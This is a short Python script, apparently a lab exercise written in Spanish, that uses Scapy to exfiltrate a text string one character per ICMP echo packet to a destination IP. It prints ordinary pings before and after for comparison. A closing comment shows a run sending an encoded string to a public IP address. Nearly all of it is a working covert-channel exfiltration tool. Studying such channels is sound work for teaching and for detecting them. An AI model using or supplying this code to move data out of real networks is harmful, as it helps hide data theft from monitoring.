import sys
from scapy.all import IP, ICMP, sr1, Raw
import time

def filtrarIcmp(texto, destino):

    for caracter in texto:
        
        ip_capa = IP(dst=destino, ttl=64, id=0x1234)
        icmp_capa = ICMP()
        data_capa = Raw(load=caracter.encode('utf-8'))
        paquete_icmp = ip_capa / icmp_capa / data_capa
        print(f"Enviando '{caracter}'...")

        respuesta = sr1(paquete_icmp, timeout=1, verbose=0)
                
        import time
        time.sleep(1)

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Uso: sudo python3 pingv4.py \"<texto>\" <destino_ip>")
        sys.exit(1)
    
    texto_a_exfiltrar = sys.argv[1]
    ip_destino = sys.argv[2]
    
    print("-" * 30)
    print("Demostración de un ping normal para referencia:")

    sr1(IP(dst=ip_destino)/ICMP(), timeout=1, verbose=1)
    print("-" * 30)

    print(f"Iniciando la exfiltración de '{texto_a_exfiltrar}' a {ip_destino}...")
    
    filtrarIcmp(texto_a_exfiltrar, ip_destino)
    
    print("-" * 30)
    print("Demostración de un ping normal para referencia (posterior):")

    sr1(IP(dst=ip_destino)/ICMP(), timeout=1, verbose=1)
    print("-" * 30)
    print("¡Proceso completado!")

#En administrador:
#python3 pingv4.py "larycxpajorj h bnpdarmjm nw anmnb" "8.8.8.8"